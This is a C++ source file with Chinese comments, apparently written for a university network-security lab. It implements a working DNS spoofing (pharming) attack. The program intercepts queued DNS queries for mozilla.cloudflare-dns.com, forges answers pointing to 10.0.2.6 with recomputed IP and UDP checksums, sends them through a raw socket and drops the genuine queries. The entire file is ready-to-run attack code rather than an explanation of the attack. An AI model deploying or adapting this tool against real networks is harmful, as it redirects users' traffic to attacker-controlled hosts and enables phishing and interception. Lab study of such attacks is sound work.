#include <iostream>
#include <cstring>
#include <arpa/inet.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <linux/netfilter.h>
#include <libnetfilter_queue/libnetfilter_queue.h>
#include <unistd.h> // <--- 加上這一行
using namespace std;

// 設定目標與教授實驗室的真實 IP
const char* TARGET_DOMAIN = "mozilla.cloudflare-dns.com";
const char* SPOOF_IP = "10.0.2.6";

// DNS 標頭結構
struct dnshdr {
    uint16_t id;
    uint16_t flags;
    uint16_t qdcount;
    uint16_t ancount;
    uint16_t nscount;
    uint16_t arcount;
};

// 在開頭加上這段給 UDP Checksum 用的偽標頭結構
struct pseudo_udp_header {
    uint32_t src_ip;
    uint32_t dst_ip;
    uint8_t placeholder;
    uint8_t protocol;
    uint16_t udp_length;
};

// 計算 IP Checksum
unsigned short checksum(void *b, int len) {
    unsigned short *buf = (unsigned short *)b;
    unsigned int sum = 0;
    unsigned short result;

    for (sum = 0; len > 1; len -= 2)
        sum += *buf++;
    if (len == 1)
        sum += *(unsigned char *)buf;
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    result = ~sum;
    return result;
}

// 提取並轉換 DNS 查詢的 Domain Name
string extractDomainName(const unsigned char* payload, int& offset) {
    string domain = "";
    int i = offset;
    while (payload[i] != 0) {
        int len = payload[i];
        i++;
        for (int j = 0; j < len; j++) {
            domain += payload[i + j];
        }
        domain += ".";
        i += len;
    }
    if (domain.length() > 0) {
        domain.pop_back(); // 移除最後的 '.'
    }
    offset = i + 1; // 加上 null byte
    return domain;
}

// 處理封包的回調函數
static int cb(struct nfq_q_handle *qh, struct nfgenmsg *nfmsg, struct nfq_data *nfa, void *data) {
    int id = 0;
    struct nfqnl_msg_packet_hdr *ph = nfq_get_msg_packet_hdr(nfa);
    if (ph) {
        id = ntohl(ph->packet_id);
    }

    unsigned char *payload;
    int payload_len = nfq_get_payload(nfa, &payload);
    if (payload_len < 0) return nfq_set_verdict(qh, id, NF_ACCEPT, 0, NULL);

    struct iphdr *iph = (struct iphdr *)payload;
    if (iph->protocol != IPPROTO_UDP) {
        return nfq_set_verdict(qh, id, NF_ACCEPT, 0, NULL);
    }

    struct udphdr *udph = (struct udphdr *)(payload + iph->ihl * 4);
    if (ntohs(udph->dest) != 53) {
        return nfq_set_verdict(qh, id, NF_ACCEPT, 0, NULL);
    }

    struct dnshdr *dnsh = (struct dnshdr *)((unsigned char *)udph + sizeof(struct udphdr));

    if ((ntohs(dnsh->flags) & 0x8000) != 0 || ntohs(dnsh->qdcount) != 1) {
        return nfq_set_verdict(qh, id, NF_ACCEPT, 0, NULL);
    }

    int offset = sizeof(struct dnshdr);
    string domain = extractDomainName((unsigned char*)dnsh, offset);

    if (domain == TARGET_DOMAIN) {
        cout << "[+] Intercepted DNS Query for: " << domain << endl;

        // 【修正 1】使用真實的 IP 總長度，而非包含 Padding 的 payload_len
        int original_ip_len = ntohs(iph->tot_len);
        int answer_len = 16;
        int new_len = original_ip_len + answer_len;
        
        unsigned char new_payload[new_len];
        // 只拷貝真實的封包內容，濾掉尾部的 Padding
        memcpy(new_payload, payload, original_ip_len); 

        struct iphdr *new_iph = (struct iphdr *)new_payload;
        struct udphdr *new_udph = (struct udphdr *)(new_payload + new_iph->ihl * 4);
        struct dnshdr *new_dnsh = (struct dnshdr *)((unsigned char *)new_udph + sizeof(struct udphdr));

        // 1. 修改 DNS Header
        new_dnsh->flags = htons(0x8180);
        new_dnsh->ancount = htons(1);

        // 2. 附加 Answer 區段 (緊接在真實資料後)
        unsigned char *ans = new_payload + original_ip_len;
        ans[0] = 0xc0; ans[1] = 0x0c;
        ans[2] = 0x00; ans[3] = 0x01;
        ans[4] = 0x00; ans[5] = 0x01;
        ans[6] = 0x00; ans[7] = 0x00; ans[8] = 0x00; ans[9] = 0x3c;
        ans[10] = 0x00; ans[11] = 0x04;
        inet_pton(AF_INET, SPOOF_IP, &ans[12]);

        // 3. 修改 UDP Header
        uint16_t temp_port = new_udph->source;
        new_udph->source = new_udph->dest;
        new_udph->dest = temp_port;
        new_udph->len = htons(ntohs(new_udph->len) + answer_len);
        
        // 【修正 2】計算正確的 UDP Checksum
        new_udph->check = 0;
        int udp_len = ntohs(new_udph->len);
        int psize = sizeof(struct pseudo_udp_header) + udp_len;
        unsigned char* pseudogram = new unsigned char[psize];

        struct pseudo_udp_header psh;
        psh.src_ip = new_iph->daddr; // 注意：這裡已經準備對調 IP 了，所以先取未來的 src
        psh.dst_ip = new_iph->saddr; // 未來的 dst
        psh.placeholder = 0;
        psh.protocol = IPPROTO_UDP;
        psh.udp_length = new_udph->len;

        memcpy(pseudogram, (char*)&psh, sizeof(struct pseudo_udp_header));
        memcpy(pseudogram + sizeof(struct pseudo_udp_header), new_udph, udp_len);
        
        // 4. 修改 IP Header (正式對調 IP)
        uint32_t temp_ip = new_iph->saddr;
        new_iph->saddr = new_iph->daddr;
        new_iph->daddr = temp_ip;
        new_iph->tot_len = htons(new_len);
        new_iph->check = 0;
        new_iph->check = checksum(new_iph, new_iph->ihl * 4);

        // 補上 UDP Checksum (必須在 IP 對調確定後算)
        new_udph->check = checksum(pseudogram, psize);
        delete[] pseudogram;

        cout << "[+] Spoofed DNS Reply injected. Redirected to " << SPOOF_IP << endl;

        // 【修正 3】自行使用 Raw Socket 發送封包，避開 FORWARD 鏈的路由綁架
        int raw_sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
        if (raw_sock >= 0) {
            int hincl = 1;
            setsockopt(raw_sock, IPPROTO_IP, IP_HDRINCL, &hincl, sizeof(hincl));

            struct sockaddr_in sin;
            sin.sin_family = AF_INET;
            sin.sin_port = new_udph->dest;
            sin.sin_addr.s_addr = new_iph->daddr;

            sendto(raw_sock, new_payload, new_len, 0, (struct sockaddr *)&sin, sizeof(sin));
            close(raw_sock);
        }

        // 把原本要去 8.8.8.8 的真實 DNS 查詢 DROP 掉
        return nfq_set_verdict(qh, id, NF_DROP, 0, NULL);
    }

    return nfq_set_verdict(qh, id, NF_ACCEPT, 0, NULL);
}
int main() {
    struct nfq_handle *h;
    struct nfq_q_handle *qh;
    int fd;
    int rv;
    char buf[4096] __attribute__ ((aligned));

    cout << "Starting Pharming Attack (DNS Spoofing)..." << endl;
    cout << "Target: " << TARGET_DOMAIN << " -> " << SPOOF_IP << endl;

    h = nfq_open();
    if (!h) {
        cerr << "Error during nfq_open()" << endl;
        return 1;
    }

    if (nfq_unbind_pf(h, AF_INET) < 0) {
        cerr << "Error during nfq_unbind_pf()" << endl;
        return 1;
    }

    if (nfq_bind_pf(h, AF_INET) < 0) {
        cerr << "Error during nfq_bind_pf()" << endl;
        return 1;
    }

    qh = nfq_create_queue(h,  0, &cb, NULL);
    if (!qh) {
        cerr << "Error during nfq_create_queue()" << endl;
        return 1;
    }

    if (nfq_set_mode(qh, NFQNL_COPY_PACKET, 0xffff) < 0) {
        cerr << "Can't set packet_copy mode" << endl;
        return 1;
    }

    fd = nfq_fd(h);

    // 接收迴圈
    while ((rv = recv(fd, buf, sizeof(buf), 0)) && rv >= 0) {
        nfq_handle_packet(h, buf, rv);
    }

    nfq_destroy_queue(qh);
    nfq_close(h);

    return 0;
}
